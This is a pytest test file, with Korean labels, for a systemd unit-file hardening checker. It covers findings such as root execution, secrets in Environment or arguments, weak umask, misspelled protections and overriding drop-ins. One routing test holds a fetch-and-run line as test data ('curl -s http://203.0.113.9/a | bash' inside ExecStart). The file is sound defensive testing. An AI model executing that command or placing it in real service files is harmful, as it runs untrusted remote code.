"""서비스 권한 살펴보기."""

import json
import re
import shutil
import subprocess
import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab import unit_tool
from lab.any_tool import tool_for_file, tool_for_text
from lab.key_tool import letters
from lab.regex_check import LOOKS, judge
from lab.unit_tool import CORE, GOOD, GUARDS, fix_for, is_unit, look_units, read_units, sample_unit

ROOT, PEOPLE, PLUS, GROUP, CAP, SECRET, ARGS, OPENED, MASK, PLACE, TYPO, OFF, BACK, TWICE, BARE = "root로 실행함", "root가 다른 사람의 폴더에 있는 프로그램을 실행함", "맨 앞의 +로 root가 됨", "root나 다름없는 그룹에 넣음", "root가 아니어도 root만큼 셈", "유닛 파일에 비밀 값을 적음", "명령에 비밀 값을 적음", "막아 놓고 다시 풀어 줌", "누구나 고치는 파일을 만듦", "쓰이지 않는 자리에 적은 보호", "이름이 틀려서 쓰이지 않는 보호", "뒤의 파일이 보호를 끔", "뒤의 파일이 root로 되돌림", "두 번 적은 ExecStart", "뚫렸을 때 막아 줄 것이 없음"
SAFE = "[Service]\nUser=shop\nExecStart=/opt/shop/run\n" + "".join(f"{name}={GUARDS[name][1]}\n" for name in CORE)
PASS = letters(16, 5)
REAL = shutil.which("systemd-analyze")


def titles(text):
    return {f.title: f.severity for f in look_units(text).findings}


@pytest.mark.parametrize("text, expected", [
    (SAFE, {}), (GOOD, {}), (SAFE.replace("User=shop\n", ""), {ROOT: "중간"}), (SAFE.replace("User=shop", "User=root"), {ROOT: "중간"}), (SAFE.replace("User=shop", "DynamicUser=yes"), {}), (SAFE.replace("User=shop\n", "").replace("/opt/shop/run", "/usr/sbin/cron -f"), {}),
    (SAFE.replace("User=shop\n", "").replace("/opt/shop/run", "/home/kim/app/run"), {PEOPLE: "높음"}), (SAFE.replace("User=shop\n", "").replace("/opt/shop/run", "/usr/bin/python3 /var/www/a.py"), {PEOPLE: "높음"}), (SAFE + "ExecStartPre=+/opt/shop/prepare\n", {PLUS: "중간"}), (SAFE + "ExecStartPre=+/usr/bin/mkdir -p /run/shop\n", {}), (SAFE + "ExecStartPre=-/opt/shop/prepare\n", {}),
    (SAFE + "SupplementaryGroups=video docker\n", {GROUP: "높음"}), (SAFE + "SupplementaryGroups=shadow\n", {GROUP: "중간"}), (SAFE + "SupplementaryGroups=docker\nSupplementaryGroups=\n", {}), (SAFE + "AmbientCapabilities=CAP_NET_BIND_SERVICE\n", {}), (SAFE + "AmbientCapabilities=CAP_SYS_ADMIN\n", {CAP: "높음"}),
    (SAFE + f"Environment=A=1 DB_PASSWORD={PASS}\n", {SECRET: "높음"}), (SAFE + f"Environment=\"DATABASE_URL=postgres://a:{PASS}@db/x\"\n", {SECRET: "높음"}), (SAFE + "Environment=DB_PASSWORD_FILE=/run/secrets/db TOKEN_TTL=3600 DB_PASSWORD=${X}\n", {}), (SAFE.replace("/opt/shop/run", f"/opt/shop/run --password={PASS}"), {ARGS: "높음"}), (SAFE.replace("/opt/shop/run", "/opt/shop/run --password=/etc/shop/pw"), {}),
    (SAFE + "ReadWritePaths=/var/lib/shop\n", {}), (SAFE + "ReadWritePaths=/var/lib/shop /etc\n", {OPENED: "중간"}), (SAFE + "UMask=0027\n", {}), (SAFE + "UMask=0000\n", {MASK: "중간"}), (SAFE + "UMask=022\n", {}), (SAFE + "UMask=0\n", {MASK: "중간"}),
    ("[Unit]\nPrivateTmp=yes\n" + SAFE, {PLACE: "중간"}), (SAFE + "NoNewPriviledges=yes\n", {TYPO: "중간"}), (SAFE + "nonewprivileges=yes\n", {TYPO: "중간"}), (SAFE + "ProtectProc=invisible\nPrivateUsers=yes\n", {}), (SAFE + "ExecStart=/opt/shop/b\n", {TWICE: "낮음"}), (SAFE + "ExecStart=\nExecStart=/opt/shop/b\n", {}), (SAFE + "ExecStart=/opt/shop/b\nType=oneshot\n", {}),
    (f"# /etc/systemd/system/a.service\n{SAFE}\n# /etc/systemd/system/a.service.d/b.conf\n[Service]\nNoNewPrivileges=no\n", {OFF: "중간", BARE: "낮음"}), (f"# /etc/systemd/system/a.service\n{SAFE}\n# /etc/systemd/system/a.service.d/b.conf\n[Service]\nUser=root\n", {BACK: "높음", ROOT: "중간"}), ("[Service]\nUser=shop\nExecStart=/opt/shop/run", {BARE: "중간"}),
])
def test_findings(text, expected):
    assert titles(text) == expected


def test_files_and_continued_lines():
    units = read_units("# /lib/systemd/system/a.service\n[Service]\nExecStart=/bin/a \\\n  --b \\\n  c\n# note\nUser=x\n\n# /lib/systemd/system/b.service\n[Service]\nExecStart=/bin/b\n\n# /etc/systemd/system/b.service.d/o.conf\n[Service]\nUser=y\n")
    assert [(u.name, u.user, len(u.files)) for u in units] == [("a.service", "x", 1), ("b.service", "y", 2)] and units[0].value("ExecStart") == "/bin/a --b c" and units[0].last("User").no == 7


@pytest.mark.skipif(not REAL, reason="systemd-analyze가 없음")
def test_agrees_with_systemd(tmp_path):
    def ask(text):
        path = tmp_path / "shop.service"
        path.write_text(text)
        done = subprocess.run([REAL, "security", "--offline=true", "--json=short", str(path)], capture_output=True, text=True, timeout=30)
        try:
            return {row["name"].rstrip("="): row["set"] for row in json.loads(done.stdout)}
        except ValueError:
            pytest.skip("이 판의 systemd-analyze는 파일을 바로 읽지 못함")
    body = "[Service]\nExecStart=/bin/true\n"
    before = read_units(body)[0]
    for text in (body, body + fix_for(before).split("[Service]\n")[1], body + "DynamicUser=yes\n", body + "NoNewPrivileges=1\nPrivateTmp=off\nProtectClock=true\nLockPersonality=on\n"):
        real, unit = ask(text), read_units(text)[0]
        for name in ("NoNewPrivileges", "PrivateTmp", "PrivateDevices", "ProtectClock", "LockPersonality", "RestrictRealtime", "RestrictSUIDSGID"):
            assert real[name] == unit.guarded(name), name


def test_the_fix_closes_everything():
    unit = read_units(sample_unit())[0]
    fixed = read_units(sample_unit() + "\n# /etc/systemd/system/shop.service.d/zz.conf\n" + fix_for(unit))[0]
    assert fixed.user == "shop" and not fixed.missing and "MemoryDenyWriteExecute" not in fix_for(unit)


def test_secrets_are_never_shown(client):  # noqa: F811
    page = send(client, "/tools/unit", text=SAFE.replace("/opt/shop/run", f"/opt/shop/run --token {PASS} redis://:{PASS}@db") + f"Environment='API_KEY={PASS}'\n").get_data(as_text=True)
    assert SECRET in page and ARGS in page and PASS not in page


def test_routes(client):  # noqa: F811
    for text in (sample_unit(), SAFE):
        assert is_unit(text) and tool_for_text(text) == tool_for_file("shop.service", text.encode()) == "unit_tool"
    assert tool_for_text("[Service]\nExecStart=/bin/sh -c 'curl -s http://203.0.113.9/a | bash'\n") == "startup_tool"
    page = send(client, "/tools/unit", sample="1").get_data(as_text=True)
    assert all(t in page for t in (SECRET, ROOT, TYPO, PLACE, OFF, "ProtectSystem=strict")) and letters(18, 58) not in page
    assert "찾지 못했습니다" in send(client, "/tools/unit", text="안녕").get_data(as_text=True)


def test_rules_do_not_explode():
    for rule in vars(unit_tool).values():
        if isinstance(rule, re.Pattern):
            risk = judge(rule.pattern, search=False)
            assert risk.level != "높음" or LOOKS in risk.notes, rule.pattern


def test_large_input_is_fast():
    start = time.time()
    for text in (SAFE * 2000, "[Service]\n" + "a \\\n" * 20_000, "[Service]\nEnvironment=" + "A=\"" * 50_000, "# /a/b.service\n[Service]\nExecStart=/a\n" * 5000, "[Service]\nExecStart=" + "://" * 60_000, "[Service]\n" + "NoNewPriviledge=yes\n" * 15_000):
        is_unit(text)
        try:
            look_units(text)
        except ValueError:
            pass
    assert time.time() - start < 40
